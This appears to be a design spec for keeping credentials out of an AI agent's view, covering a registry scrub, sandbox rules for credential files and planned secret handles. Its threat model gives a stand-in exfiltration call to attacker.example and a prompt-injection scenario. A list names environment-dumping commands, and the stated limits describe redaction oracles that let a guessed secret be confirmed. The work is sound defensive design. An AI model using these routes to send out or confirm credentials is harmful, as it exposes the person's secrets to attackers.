# Idea: secrets an agent can use but never read

**Status: this file owns what the model can see of a secret; the handles are not started.** Written down on 2026-09-15
as an idea to come back to. Built since: the secret registry, scrubbed by value at every crossing (#1948, e8508959;
"The scrub as built", below), and the parts the table below marks built. The handles are not, and the sketch under
[Shape](#shape-a-sketch-unvalidated) is a guess to be argued with, not a design.

## What the model can see of a secret: the one table (2026-11-24)

A secret can reach a model in two ways: its VALUE turns up in text the model reads, or the model reads the FILE that
holds it. The two tables below say what the model sees for each, by surface and by platform, and what is built. Every
other spec keeps its mechanism and points here for the answer. Where another file disagrees with these tables, that
file is wrong and gets repaired. Read from main at 81192e50 and window-ml-host 0.10.0 (main at 9f99501), before
window-ml-host#58.

**A value in text.** A registered value is one in the registry ("The scrub as built": at most 64 entries, 8 to 512
characters, matched as written and in its JSON, percent, base64 and shell forms).

| Where the value would cross | What the model sees | State |
| --- | --- | --- |
| A tool result, the lines the loop appends, an `ml.sh` head and each `ml.sh.read` range, live output, a peek tail, a resumed history, the utility model's calls, what the run stores beside a result, a nested ask | `[REDACTED:<NAME>]` in place, and one count line on a tool result | built (#1948) |
| A model request a page started; an error answered to a page | a bare `[REDACTED]`, no name, no count | built (#1948) |
| What the person sends (the turn, a right-clicked element, attached text) | `[REDACTED:<NAME>]`, unless the person sent it as is | built by registered value (ruling 39); the shape detector is not |
| A session row leaving the worker (lists, search, the hub, the HUD) | `[REDACTED:<NAME>]` | built (ruling 61) |
| Bytes read from `/files` (`ml.fs`, Python's mount) | each byte of a match is `*`, so sizes and offsets hold | built; the per-secret fake value and the write-back (rulings 100, 101) are not |
| A file's NAME under `/files` that holds a registered value | the listing shows the raw name; the file block of the turn shows it redacted | a defect (the session-store lane's account, 2026-11-24), repaired in the reader |
| A GitHub token, registered or not | `[a GitHub token]`, by its shape | built, the one pattern there is |
| Any other unregistered key shape (`sk-`, `AKIA`, a JWT, a PEM block, URL userinfo) | the value | not built (scrub PR 2; ruling 39's detector for the person's input) |
| A value in a password field of a page | the value | ruled (30), not built |
| A value of a hidden file that a program the person allowed prints | the value, unless it is registered | open design ("Open questions", below) |
| A value in an image; a value cut, reversed or encoded outside the forms above; a value under 8 characters; the model's own tool arguments | the value | stated limits |

**A file that holds secrets.** Three readers exist. The `/files` reader serves the browser's copy of a session's files
to `ml.fs`, Python's mount and the file browser. A program started through `ml.sh` is bound by the host's sandbox, which
differs by platform. A call run `host-plain` is bound by nothing.

| File | `/files` reader | `ml.sh` program, macOS (Seatbelt) | `ml.sh` program, Linux (bubblewrap, Landlock) |
| --- | --- | --- | --- |
| `.env`, `.env.*` (not the templates `.env.example`, `.env.sample`, `.env.template`) | name listed with `hidden: true`; a read is refused in words naming it as hidden; built (#2088) | name listed; read EPERM and write denied, at any depth | name listed; read EACCES and write EROFS at each root's TOP only, and `$HOME/.env`; `root/app/.env` is READABLE (the stated gap) |
| `.netrc`, `.git-credentials`, `.pgpass` | held at a root's top, as above | unreadable at any depth | held at each root's top and under `$HOME`; deeper, readable |
| Credential directories (`.ssh`, `.gnupg`, `.aws`, `.azure`, `.kube`, `.docker`, `.password-store`, Keychains, `.config/gh`, `.config/gcloud`) | not a default of the browser copy | unreadable at any depth | masked under `$HOME` only |
| `*.pem`, `id_*` and other secret-looking names inside a root | readable | READABLE; `rg pattern .` reads `root/key.pem` | the same |
| A path a `hide` policy matches | held like a dotenv file; built (#2088) | read and write denied, by a rule after the template allow; built (window-ml-host#58, released in 0.11.0, and #2155) | resolved against the tree when the call starts and each match masked, so a file made later is readable to that call; past 256 matches the spawn fails; built, as for macOS |
| A path a `show` policy matches | released, readable and writable | released by an allow after the denies, never over a credential directory; built, as above | not masked; built, as above |
| A held path NAMED in a call's marked path argument | not applicable | the call asks; approved, that path's READ is re-allowed for that call, and nothing else | the call asks; approved, the path is readable. Two DEFECTS at host 0.10.0 (the files-host lane's reading of `src/sandbox.rs`, 2026-11-24; the second checked by the coordinator): a named file at a root's top is also WRITABLE, and a named file under a credential directory unmasks the WHOLE directory for that call (`~/.ssh/id_ed25519.pub` named, the private key readable). Both are repaired on window-ml-host's main by its #59 (50430e62, 2026-11-24): a named secret opens only itself, for reading only. Released in 0.11.0 |

- **A hidden file's NAME is listed everywhere, and its content nowhere.** That is Shane's position (2026-11-24): the
  model should know a `.env` exists. No reader leaves the name out.

- **A secret-looking name that is not held is flagged, never hidden.** The host's name check (`secret` on a path
  argument: `.env`, `*.pem`, `id_*`, `.ssh/` and the rest of `SECRET_PATTERNS`) makes a call that NAMES such a path
  ask. It does nothing for a program that walks to the file.

- **Who may free the ask on a named held path.** As built, the read is outside the free tier and a policy may answer
  it. As ruled (34; [`POLICIES.md`](POLICIES.md), "Hiding files"), no `allow` policy frees it and the durable way is a
  `show` entry. The ruled form lands with the host half of the hide list.

- **One secret does reach a process today.** A credentialed `gh` call gets the person's GitHub token as `GH_TOKEN`
  from the host ([`PROGRAM_MANIFEST.md`](PROGRAM_MANIFEST.md), "The credentialed profile"). It always asks, the worker
  never holds the value, and a printed token is scrubbed by its shape.

- **The masked state is ruled and not built** (ruling 113, 2026-11-24; "A masked file", at the end of this file). When
  it is built, the dotenv row above changes on every reader: the name is listed, a read gives the keys with each value
  replaced, a write through the extension's own code puts the real values back, a program the person allowed reads the
  real file, and every other program reads the masked copy or is refused. Until then the row stands as written.

**Where each part's detail lives.**

| Part | Owner |
| --- | --- |
| The registry, its forms, each crossing, the limits | this file, "The scrub as built" |
| `hide` and `show` entries, the defaults' ids, which entry wins, the card and the command | [`POLICIES.md`](POLICIES.md), "Hiding files" |
| What the sandbox holds on each platform, and each gap | window-ml-host's SANDBOX.md; the `hiddenSecrets` and `secret` facts in its PROTOCOL.md |
| The `/files` reader, its length-keeping mask, hidden files in a backup | [`FILE_ATTACHMENTS.md`](FILE_ATTACHMENTS.md) |
| The credentialed `gh` call | [`PROGRAM_MANIFEST.md`](PROGRAM_MANIFEST.md) |
| A value typed into a prompt (`getpass`, a program's stdin) | [`SHELL_INTERACTIVE.md`](SHELL_INTERACTIVE.md), with the answers in "Amendments", below |

**What each ruling's state is.** Built: the registry scrub (#1948), ruling 39's scrub of the person's input by
registered value, ruling 61 (session rows), ruling 34's entries in the extension's readers (#2088). Not built: the
handles; the key-shape patterns but the GitHub token's; rulings 30 (page password fields), 32 (hash-only entries), 33
and 94 (the inbox item), 93 (personal details), 100 and 101 (the write-back), 113 (the masked file); ruling 34's host
half.

## The idea

Let an agent act with my credentials (an API token, a session) without the credential ever entering its context,
its tool results, the run log or an export. The model gets a handle it can pass to the places that need it, and
there is no operation that turns the handle back into the secret.

The browser already has this shape: a WebCrypto `CryptoKey` created with `extractable: false` can sign and decrypt,
and no API will hand you its bytes.

It came out of the read-only `exec` dialect ([`docs/dev/readonly-exec.md`](../dev/readonly-exec.md)), where what a
script can express is already the permission. A secret handle is the same move for authority: what the dialect
cannot say, the model cannot do.

## Threat model first

Hiding the value is the easy half. These are the ways a secret leaks anyway, and a design is only as good as its
answer to each.

1. **Exfiltration by destination.** `send({ auth: handle, url: "https://attacker.example/" })`. If the model chooses
   where the credential goes, it is gone, and a prompt injection on the page is exactly what would ask for that. A
   secret has to be bound to where it may be sent, the way `FETCH_SHEET` is hard-locked to `docs.google.com`.
2. **Reflection.** The legitimate destination sends it back: an endpoint that echoes request headers (httpbin's
   `/headers`), an error saying `invalid token ghp_…`, a debug field. The response lands in the model's context. A
   scrubber can remove the exact value and its common encodings (base64, URL-encoding), but a partial or transformed
   echo gets past it: redaction lowers the rate, it does not close the hole.
3. **Authority, not value.** An agent that cannot read a GitHub token can still delete a repository with it. Hiding
   the value does not limit what the value can do. The grant has to be attenuated: which origin, which methods,
   which paths, perhaps read-only.
4. **The page world.** `window.ml`, the read-only dialect and an approved `exec` all run in the page's main world,
   which a hostile page owns: it can patch `fetch`, read any object reachable from a global, and watch outgoing
   requests. So the secret can never be in the page, not even inside a closure. It stays in the service worker, and
   the request that carries it is made there.
5. **Oracles and side channels.** A response that differs by some property of the secret (its length, a prefix
   match on a lookup endpoint) leaks bits over several calls. Unlikely for bearer tokens, worth a sentence per API.
6. **Forged handles.** If a handle is just a name (`"github"`), the model can write one. That is only safe if the
   authority lives in the run's GRANT rather than in the handle: a forged handle then reaches only what the run was
   already allowed to use.

## Shape (a sketch, unvalidated)

- **Secrets live only in the service worker**, stored when I add them, each with a scope written at the same time:
  exact origins, allowed methods, path prefixes, and where it goes in the request (`Authorization: Bearer …`, a
  header name, a cookie).
- **A run is granted secrets by name**, the way a run is given tools today. The grant is what carries authority; the
  handle the model sees (`ml.secret("github")`) is an empty, frozen, null-prototype object holding no data, so
  `JSON.stringify`, `Object.values`, spread and string coercion have nothing to find.
- **The only sink is a background fetch**: something like `ml.fetch(url, { auth: handle })`. The worker checks the
  URL against the secret's scope, injects the credential, makes the request, scrubs the response, and returns it.
- **Approval** does not fit the dialect's rule, because a request has effects. It needs a third category: an effect
  through a declared, scoped capability. Asked once per run and secret, perhaps, and then free inside the scope.
- **Logs and exports** show the handle as `[secret: github]` and never the value, on every surface, including the
  raw model-facing view AGENTS.md requires.

## How it meets the other specs (2026-10-15)

The idea was written before policies, the effect algebra, the process host and the Python dialect existed on paper. Each
of them has a place for it, and together they answer parts of the threat model above.

- **A secret's scope is a policy.** The origins, methods and path prefixes written when the secret is stored are a
  predicate over a call's resolved facts, attached to the secret and evaluated like any other
  ([`POLICIES.md`](POLICIES.md)); it is the fifth hand-rolled grant store in that spec's table. Attenuation (threat 3)
  is then the same mechanism as every other "decide this without asking": a person narrows a scope the way they narrow
  a policy, on the one page that lists them.
- **In the effect algebra a secret is a resource with one operation.** `use(secret(name))` exists; `read(secret(name))`
  does not, in any vocabulary ([`EFFECTS.md`](EFFECTS.md)). A policy can see that a call carries a secret
  (`c.effects.uses("github")`) and bind it to a destination, which is threat 1 as a set predicate. A file the host flags
  as secret-looking is `read(fs(path))` with `secret: true`, inside no bound at all, the sandbox's included, because
  the harm is disclosure and no enforcer bounds that.
- **Processes are a sink**, and the biggest one ([`SHELL.md`](SHELL.md), "Security invariants"). A script names the
  handle in `env` (`{ GITHUB_TOKEN: ml.secret("github") }`); the policy sees the NAME; the host injects the value at
  spawn, into the environment or a credential helper, only for a program whose manifest may receive that secret.
  Reflection (threat 2) is answered by scrubbing the registered values from a process's output before any script or
  model reads it (`scrubSecrets` in `src/secret-scrub.ts` is the existing form of this, for the backend's own secrets).
  AMENDED 2026-11-17 (the coordinator's call, under ruling 18's order): the scrub sits in the WORKER, not the host, so a
  registered value can pass between the stages of a pipe on the host, and the host's `sha256` and `size` are over the
  raw bytes ("The scrub as built", below). A program whose manifest says it `echoes` its environment is refused with a
  secret present ([`PROGRAM_MANIFEST.md`](PROGRAM_MANIFEST.md)); that refusal lands with the handles slice, since until
  then no REGISTERED secret can reach a process (the one value a process is handed is the GitHub token of a
  credentialed `gh` call, which the host holds and the worker never does; the table at the top). In host mode the person's own credential files and helpers are on disk,
  which the secret path flag and the scrubbed environment are for.
- **A secret lives beside its sink.** The worker holds the ones `ml.fetch` injects; the host holds the ones processes
  need (the OS keychain is the natural store); a handle names a secret wherever it lives, and the grant is evaluated
  where decisions are made, in the worker. The value never travels to a place that only decides.
- **On the wire a handle is a tagged name**, `{ "$secret": "github" }`, and never a value in either direction
  ([`ML_WIRE.md`](ML_WIRE.md)). Threat 6 (forged handles) is answered as the sketch hoped: the authority is the run's
  grant, so a forged name reaches only what the run already had.
- **In the Python dialect a handle is a receiver kind with no attributes and no methods**, whose `repr` is
  `[secret: github]`, passable only to an `ml` member whose manifest lists `use(secret)`
  ([`PYTHON_DIALECT.md`](PYTHON_DIALECT.md)). The persistent namespace holds the handle, never a value, because the
  value never enters any Python process. The JS dialect gets the same kind, and a script that names `ml.secret` never
  runs in the page's main world (threat 4), by the rule that already routes `ml.current` and `ml.sh` to an isolated
  world (`execNames` in `src/sw/exec-routing.ts`).
- **The backend's own URL and key are the built-in secret**, already handled this way: never to a page or the model
  (`src/sw/sw-scrub.ts`), never to a process.

## Scrubbing is by VALUE, in the harness, and says when it fired (2026-10-21)

From an incident on the GPU box the same day (the mlbox session's report): an agent read a container's environment
through a filter it wrote itself, `grep -vi "pass\|key\|token"`, and a live password printed anyway, because it sat in
the VALUE of a variable whose name gives no hint, inside a URL's userinfo (`...=tasmota@http://user:password@host`).
The value was in a gitignored `.env` the whole time. What that fixes in this spec's wording:

- **A denylist of NAMES written by the agent per command is the wrong layer.** Secrets hide in values of harmless keys
  (URLs, DSNs, connection strings, command lines), and a one-off filter under time pressure misses them. The scrub
  belongs between a tool's raw output and anything that reads it (the model, a pipe, a log, an export), and it never
  depends on the agent remembering. `scrubSecrets` already sits there for the backend's own secrets; the rule is that
  it takes a REGISTRY (every value the person marked secret, from a listed `.env`, the keychain, a handle's value) and
  runs on every tool result, file read and process output, matching the value and its obvious encodings (URL-encoded,
  base64, JSON- and shell-escaped). By value there are no false negatives for a known secret.
- **Patterns are the second line, for what nobody registered**: URL userinfo (redact the password, keep the host),
  `Authorization: Bearer|Basic`, the common key shapes (`sk-`, `ghp_`, `AKIA`, a JWT, a PEM block), `password=` and
  `secret=` pairs, a high-entropy token beside a credential word. Lower precision, so a match is replaced with a
  placeholder, never a refused call.
- **Commands that dump an environment are known to the manifest**, which is what `echoes` already says
  ([`PROGRAM_MANIFEST.md`](PROGRAM_MANIFEST.md)): `env`, `printenv`, `set`, `docker inspect`, `docker exec … env`,
  `/proc/*/environ`, `ps e`, `systemctl show -p Environment`, `kubectl get secret`, `git config -l`, a read of a `.env`
  or a credentials file. Refused with a secret present, scrubbed otherwise; a manifest that misses one is a finding.
- **A registered value in a tool's INPUT is flagged too**: the command line is logged as well, so a secret belongs in a
  handle or a temporary env file, never in argv.
- **The output says it was touched**: `[REDACTED:PLUG_PASSWORD]` in place, and "1 secret redacted (PLUG_PASSWORD)"
  appended, name and count only, never the value, so the model does not conclude the value is absent. The check "does
  this output contain secret X" is offered as a count, which is the practice that was already in use by hand.
- **The same scrub runs on persisted transcripts and exports**, so an unregistered secret that slipped through is fixed
  after the fact: register the value, re-scrub what is stored, report which sessions held it, and the person decides
  on rotation.

The test that discriminates: `FOO_SOURCES=a=x@http://u:REALSECRET@10.0.0.1` with `REALSECRET` in a registered `.env`
comes out redacted by value; the same line with it unregistered comes out redacted by the userinfo pattern. Not
built; this is the shape the scrub grows into, recorded so the next builder does not start from a name list. Being
built, 2026-11-17: "The scrub as built", below.

## The scrub as built (2026-11-17)

The order is Shane's (ruling 18: H10, containment, this scrub, H11 to H16, handles last). The worker seat, the
registry's source and the bounds below are the coordinator's calls, 2026-11-17, under that order. Two PRs: the registry
by exact value first, the key-shape patterns second, each pattern on by default only with a false-positive rate measured
on real captured output in its PR.

- **The seat is the worker.** Every text that crosses from the worker into a script or the model passes one scrub,
  [`forModel`](../../src/sw/sw-scrub.ts) extended with the registry:
  - a tool result, at the agent loop's hook ([`agent-loop.ts`](../../src/agent/agent-loop.ts), `deps.forModel`), in
    the worker-hosted loop;
  - a page-started model request, where it leaves the worker for the backend
    ([`background.ts`](../../src/background.ts), `FETCH_LLM` and the stream port, keyed on the sender, never on anything
    the page says): no registered value leaves the worker to a model backend in a page-started request. Every message
    role is scrubbed, the user's included (the page composed all of them), with a bare `[REDACTED]`, no name and no
    count line, so a registered name never reaches the model a page drives, and nothing is reported back to the page: no
    count, no flag, no difference in an answer. This covers the page-hosted loop
    ([`ml-agent-run.ts`](../../src/ml/ml-agent-run.ts)), whose scrub cannot run in the page (threat 4); a page-reachable
    scrub message would be an oracle and does not exist (the coordinator's call, 2026-11-17, under ruling 18's order);
  - the lines the loop appends after that hook (the `@tool:` line, the cut line, the budget line);
  - an `ml.sh` output's head and every `ml.sh.read` range, where they cross from the worker into the script
    ([`sh-call.ts`](../../src/shell/sh-call.ts) `headText`, [`sw-shell-call.ts`](../../src/sw/sw-shell-call.ts)), and
    the run's token store keeps the scrubbed head: a script never holds a registered value, so nothing it returns,
    logs or passes on can carry one. A `python_exec` cell reaches `ml.sh` only over the `ml` wire, whose `sh.run` and
    `sh.read` members call the same two functions ([`sw-ml-wire.ts`](../../src/sw/sw-ml-wire.ts)), so it meets the
    same two crossings and no other;
  - a tool's live output to the sidebar (`streamOutput`, emitted before the hook and kept in the JSON export): the
    text so far, scrubbed whole at each delta, its tail held back as a head's is;
  - a running call's peek tail, which reaches the model through `forModel` already (the task's tail and its stored
    value, [`sw-shell-call.ts`](../../src/sw/sw-shell-call.ts) `peekTail`, and the task messages);
  - a resumed run's history ([`forModelHistory`](../../src/sw/sw-scrub.ts)), so a value registered after a session
    was stored is scrubbed from what a resumed model is sent, though the stored session still holds it;
  - the utility model's calls ([`forModelMessages`](../../src/sw/sw-scrub.ts), on `utilityCall`): a session's title,
    made from its task, and every `side.call`, in every role, on copies; the call is not sent when the registry cannot
    be read;
  - the run log's `key`, which keeps an error's raw text for extension pages: the registry's values are scrubbed from
    it, and the backend's own URL, key and filter stay there as today;
  - what the run keeps beside a tool result (`forStored`, the loop's `scrubStored`): the tool's Out render, which the
    sidebar and both exports draw, and so a pointer's fuller capture, which a later `@tool:` read hands a script or the
    model. Every string in it is scrubbed as the result is, without the count line; image data is not scanned;
  - a nested ask as the step's event keeps it ([`sw-asks.ts`](../../src/sw/sw-asks.ts), `forStored` through
    `AskRun.keep`, ruled 2026-11-19): its facts, why it asks, the person's note and the call's outcome, each failing
    closed to withheld. The session server and so the chat page, the phone and a backfill, the store, the DevTools
    ring, the cross-page replay and both exports hold that copy, a registered value as `[REDACTED:<NAME>]`. The raw
    facts of an ask still waiting reach only the live card the person answers from (the page's card and overlay, a
    DevTools panel already open) and are dropped when it settles; an export taken while it waits leaves its facts out.
    A policy judges the raw facts, held in the worker's memory; `run.approvals` and the external approver read the kept
    copy. A nested ask offers no "remember", and its run-log records carry only its kind and seq. A step an older build
    stored with its ask's raw facts is scrubbed as it is read back from the store, which is not rewritten;
  - an error answered to a page (`forPage`): every string under an error key, at any depth beneath it, the config's
    secrets and then each registered value as a bare `[REDACTED]`, so a page never learns a name. It waits for the
    registry and fails closed to "The request failed."
- **The host does not scrub.** A process's held output stays its raw bytes, so a registered value can pass between
  the stages of a pipe on the host (an OS pipe, which never crosses into the worker); it is scrubbed before any script
  or model reads it. `done`'s `sha256` and `size` are over the raw bytes. A scrubbed read says so: a text range comes
  back with its matches replaced, a binary range as scrubbed bytes with `scrubbed: <n>`, and either may be shorter or
  longer than `length`.
- **A cut never lets a prefix through.** A read range is fetched with a margin of the longest registered form on each
  side and scrubbed whole, and a match that overlaps the range is replaced where it overlaps. A head whose last bytes
  are the start of a registered form is cut before them, and its `complete` is false.
- **The registry**, by name and value, is `ml_secret_registry` in `chrome.storage.local` (never sync), declared in the
  state registry beside its store. It is class secret under [`MODEL_SETTINGS.md`](MODEL_SETTINGS.md) ("Not settings,
  never writable"): never in `GET_CONFIG`, `ml.settings()` or an answer to any page-reachable message, never written by
  `change_setting`, and not a key of `MlConfig`. The person adds an entry in the DevTools Settings panel, through a
  message only an extension page may send; the panel gets names and a count back, never a value. The backend's own
  URL, key and model filter stay the built-in entries (`secretsOf`). Bounds, each refused when an entry is added:
  at most 64 entries; a value of 8 to 512 characters (a shorter one would match ordinary text, and the margins and
  the base64 forms grow with a longer one); a NAME matching `[A-Z0-9_]{1,40}`, since it is written into model-facing
  text. `ml_secret_registry` is in no backup, export or archive-folder file (the backup inventory classes it `never`),
  the state inspector shows its names and a count, never a value, and the housekeeping log records a read of the store
  that failed (`secrets`/`registry-unreadable`), with no name and no value.
- **Before the registry is read, no crossing reads it as empty.** The worker starts the read when it starts. A crossing
  that can wait (a tool result, a page-started request, an `ml.sh.read` range) awaits it; one that cannot (a live
  output's delta, the loop's appended lines, the run log's `key`) shows nothing, or a held-back line, until it is done.
  A store that cannot be read fails each waiting crossing closed and is read again by the next one, and a change the
  store reports while the first read is in flight wins over that read.
- **The forms matched** for each value: as written, JSON-escaped, percent-encoded, base64 (standard and URL-safe, at
  each of the three byte alignments a value can take inside a longer base64 run) and shell-escaped (single-quoted with
  `'\''`, and backslash-escaped).
- **The output says it was touched.** Each match becomes `[REDACTED:<NAME>]`, and the tool result ends with one line,
  `1 secret redacted (PLUG_PASSWORD)`, names and a count, never a value. What the run stores and exports is what the
  model saw, so the sidebar (its live output included), the run log and both exports never hold a registered value
  that arrived after it was registered.
- **Known limits**: images; what the person or a page sends is scrubbed by registered value only (ruling 39, PR 1: the
  turn's words, a right-clicked element, its files' text and the page context a run starts with, behind
  `scrubPersonInput`), so a token in it that is neither registered nor the extension's own key reaches the model until
  the shape detector (ruling 39, PR 3); a value that was transformed or only partly echoed (threat 2); a value
  registered after a session stored it (re-scrubbing stored sessions is a later slice); anything a pattern does not know
  until PR 2 (the one pattern applied today is the GitHub token's shape, `GITHUB_TOKEN` in `src/secret-scrub.ts`); a
  script or model that already holds a guess can confirm it, by echoing the guess and seeing the marker, and attempts
  are unbounded, so any value the model can enumerate (a dictionary word, a default credential, a name plus a year, a
  known-format token) is recoverable in a single call: the 8-character floor is a dictionary bound, not a length bound
  (Shane, 2026-11-25, under ruling 113, whose mask widens the values this tests and not the mechanism); the model's own
  tool arguments, which are not scrubbed; an approved page that drives a model can confirm a full guess it already holds
  if the model repeats the marker, and learns no name; the page-world tool results of a page-hosted run stay the page's
  own and are not scrubbed for the page; a page whose own text comes back in an error (a refusal that quotes what it
  refused) can confirm that a guess equals a registered value, by seeing `[REDACTED]` where its text was, though never
  which one; a registered value at rest in the value store behind a pointer (a `fetch_url` page's whole text, a stored
  table) until PR 2 scrubs it where it is written: every model-bound read of it (a `@tool:` read, a pipe's head, range
  or grep, the output of a script that called `ml.dereference`) crosses the scrub, so what remains is the value at rest
  and an approved script that reads it and transforms it before printing; a registered value inside an answer's `data`
  to a page (anything not under an error key) is not scrubbed, since the data is the handler's answer and only the error
  text is the worker's own; `GET_CONFIG`'s answer to a page is not run through the registry, by design, since what keeps
  a secret out of it is `publicConfig`'s fixed key list (`redteam-lifetimes-config.test.mjs`,
  #1942, enumerates it, no secret key among them), and a public value equal to a registered one reaches the model only
  through a crossing that scrubs it (a page-started request, or a tool result that read the page); when the registered
  secrets cannot be read, the stored scrub (`forStored`, which takes an object's keys as it takes its values) keeps a
  key only when it has a schema's shape (letters only, lowercase first, at most 32: `type`, `byColumn`), so the record
  keeps its shape, and a registered value of that shape used as a key survives that path.
- **Deferred to the handles slice**: reading values from a listed `.env` (a new host message), the keychain, a handle's
  value, and the `echoes` refusal.

### Where the scrub cut: the redaction pill (2026-11-29)

Where the scrub cut, the rendered views draw a pill (Shane's request, the coordinator's design review of 2026-11-29). The
registry scrub (`scrubRegistry`) records each cut it makes as `[start, name]`: `start` is the offset of its
`[REDACTED:<NAME>]` in the text it RETURNS, in UTF-16 code units of that stored string, and `name` the entry's name. It
never records the value, and never the length of what it cut, which differs with the form matched (as written,
JSON-escaped, percent-encoded, base64, shell-escaped): the placeholder's own length is the only length a cut implies.
The loop's hook keeps a tool result's cuts on the step as `redactions`, over `result` (`modelResult` only appends, so
they hold for it too). The turn scrub (`forTurn`) keeps the cuts in the words the bubble shows as the turn's
`display.cuts` (`withAsIs`). A view draws a pill ONLY at a recorded cut, and only where the text at that offset is
exactly `[REDACTED:<name>]` with the recorded name (`splitCuts`). Anything else is dropped, and the text draws as written:
a cut out of bounds, before or inside the previous one, with a name the registry's own rule refuses, or over text that is
not its placeholder. The name rule is the registry's (`REGISTRY_NAME`, `[A-Z0-9_]{1,40}`, src/secret-registry.ts), plus
the turn scrub's `window-ml-api-key`; if the registry ever admits a name the pattern drops, the registry's rule wins and
the pattern follows it. So `[REDACTED:X]` printed by a page, a tool or a file name draws as plain text, and a page that
supplies `redactions` or `display.cuts` has them removed by the worker and by the content-script shell
(`withoutPageCuts`).

What is stored and exported stays what the model saw. The raw view keeps the literal token and draws no pill. The JSON
export carries `redactions` and `display.cuts`; the Markdown export keeps the token. `redactions` reaches the chat page,
the phone and a hub client with the step, and `display.cuts` with the turn's event, which the session relay forwards
whole; each carries nothing the text does not: an offset into it and a name already written there. No surface gains a value. A step or turn stored before this has no cuts and draws no pill. That includes
a person's turn, whose bubble drew its markers by matching the text before this (`splitMarks`, now removed): a page
could forge one there through a site's turn.

The pill's hover line is "A secret was stripped here: the value of `NAME`. The model saw only this placeholder. Click to
open it in Secrets." A click opens Settings at Secrets, scrolled to that name, with the header's back arrow returning to
the session. Where Secrets cannot be opened (the phone, the web build, a hub client: no `openAddress`), and for the
extension's own key, the last sentence is "Secrets are managed in the extension's Settings." and there is no click. A
secret since removed lands on Secrets with the line "No secret is named `NAME` now; it was removed after this run." The
name is the registry's only key, so a name removed and added again points at the entry of that name now.

**Real cuts that draw as plain text until slice 2.** A cut in a tool's result draws a pill when the loop's hook made it,
which covers an `exec` or `python_exec` result printing a registered value it read anywhere but through `ml.sh`.
`forModel` also runs INSIDE some paths, before the hook, and the hook steps over the markers it finds already written,
so those cuts are not recorded and their placeholders draw as plain text: `ml.sh` and `ml.sh.read` output handed to a
script (the script's code then decides what reaches the result, so a position cannot be carried through it), a
detached `python_exec`'s tail, a task's tail and its outcome (`task`, and the inbox line). Most real cuts come through
`ml.sh`, so this slice alone is not the feature. Also without a
pill: the stored Out render and `ml.sh` spans (`forStored`, each string scrubbed apart), the live stream (`forLive`, which
scrubs after the stream's clip and holds a tail; the settled step draws the pill), session rows (`forRow`), the run log
(`forPerson`), the mount's `*` filler (no name) and the config's `[API key]` placeholders (not registered secrets).

## Open questions

- Is per-API scoping bearable to set up, or does it need presets (GitHub read-only, one Google Sheet)?
- Can scrubbing be made good enough for the APIs that matter, or do some APIs have to be marked as echoing and
  refused outright?
- Where does the model's authority stop: can a handle be passed to a server-side tool (OpenWebUI) at all, given
  that the server would then hold it?
- Does this belong in the harness only, or also on the server, for model-provider keys a client should never hold?
- **Scrubbing a hidden file's values (RULED 2026-11-24, ruling 113; "A masked file", at the end of this file).**
  Shane: reading a dotenv file and registering its values is a convenience worth having, which the person can switch
  off per file, with the person registering values themselves as the ideal. That reverses the coordinator's earlier
  recommendation against it. The text below is the design as it stood before the ruling, kept for its objections,
  each of which the ruled section answers or states as a limit. The sandbox keeps a hidden file (a dotenv file, a
  credential file, and a path a `hide` policy
  holds once the host applies those entries) unreadable, but a program the person runs can still load it and print
  a value, and the registry scrub ([#1948](https://github.com/parawanderer/window-ml/pull/1948)) catches only values
  the person registered. The idea: the host parses a hidden file when the call is spawned and sends its STRING LEAVES
  to the worker, which adds them to the session's registry, so an echoed value is scrubbed like a registered one. What
  it would take, and what stands against it:
  - *Formats.* Dotenv, JSON, YAML and TOML, parsed by the host's own fixed parsers. A parser the person supplies is
    refused: parsing a hidden file is running code over its bytes, and the sandbox exists so that nothing does.
  - *Which leaves.* String leaves of 8 to 512 characters, the registry's bounds. A shorter value stays the channel's
    to hold, not the scrub's.
  - *False positives.* A config file's leaves are mostly not secret (`localhost:5432`, `production`, a URL), and every
    leaf of 8 or more characters would be redacted wherever it appears, in output that never touched the file. A
    choice by key name (`*_KEY`, `*_TOKEN`) is a heuristic and is left out; the person registering values is the
    precise path.
  - *A redaction oracle the person did not choose.* With a hidden file's leaves in the registry, a script that guesses
    a leaf and prints the guess learns it was right by seeing it redacted. Config leaves are low-entropy (a port, a
    hostname, an environment name), so guessing is cheap, and unlike a registered value the person never chose to
    expose this check.
  - *The 64 cap.* The registry holds at most 64 entries; a dotenv file can hold more than that alone. Values from
    hidden files would need their own bound and the fail-closed rule page values have: at the bound nothing held is
    dropped, and output from the call stops crossing.
  - *The host-to-worker crossing.* The values would leave the host process for the worker in plaintext over the
    native port, a crossing that no secret makes today. Kept, they belong where page values are kept
    (`chrome.storage.session`, never the local store). Over the hub, the crossing refused is the host's to a REMOTE
    runtime: a host reached through the hub never sends a hidden file's leaves, in any form, to the runtime across
    devices; only the host's own machine's worker could receive them.
  - *A hash-only route.* The host could send ruling 32's `mask` entries instead (`L`, `F` and `C` per form), never the
    value. The cost: the host must hold the filter key and run a second `valueForms`, pinned to the worker's by shared
    vectors so both derive the same forms; and the weak-value limit applies in full, since a config leaf is exactly
    the low-entropy value a stolen hash gives to offline guessing.
  - *Relation to handles.* Reading a listed dotenv file's values is already deferred to the handles slice, where a
    value is used without being read; this would be the scrub half of the same reading, and is decided with it.

## Prior art

- **WebCrypto non-extractable keys**: use without read, enforced by the platform.
- **Object capabilities** (the E language, Mark Miller; SES / Hardened JavaScript): authority carried by unforgeable
  references, attenuated by wrapping them. Sealer/unsealer pairs are close to the handle here.
- **Macaroons**: bearer tokens that carry their own caveats (origin, expiry, path), attenuated by the holder.
- **CI secret masking** (GitHub Actions redacts registered secrets from logs): the redaction half, and a record of
  how often transformed values get past it.

## Amendments after the scrub (2026-11-18)

Four rulings of Shane's that build on the registry scrub ([#1948](https://github.com/parawanderer/window-ml/pull/1948),
"The scrub as built"). The coordinator's calls under each are marked as such and were surfaced to Shane. Of this
section, ruling 39's scrub by registered value and ruling 61 are built; the rest is not (the list under the table at
the top). Ruling 30's value scrub lands after scrub PR 2, its channel mask with handles; ruling 32 lands before
handles; ruling 33 lands once ruling 32's store and its Settings page exist; ruling 39's by-value half lands after
#1948, its shape half in its own PR. Rulings 40 to 42 and 44 settle four of ruling 39's open points, and ruling 43
adds LLM provider tokens to its shape list; all five are written into its section. Rulings 93 and 94 (2026-11-20) add
a third kind, the personal detail, and the inbox item's text for the three kinds.

### Page password fields are masked from the model (ruling 30)

**What is held.** A value in a password-class field (below) that the run's own `type` calls did not write. The
exemption is exact: a field is exempt only while its current value EQUALS what the run's own `type` calls wrote into
it. A value the person typed, one the browser or a password manager filled, and one the run typed part of and someone
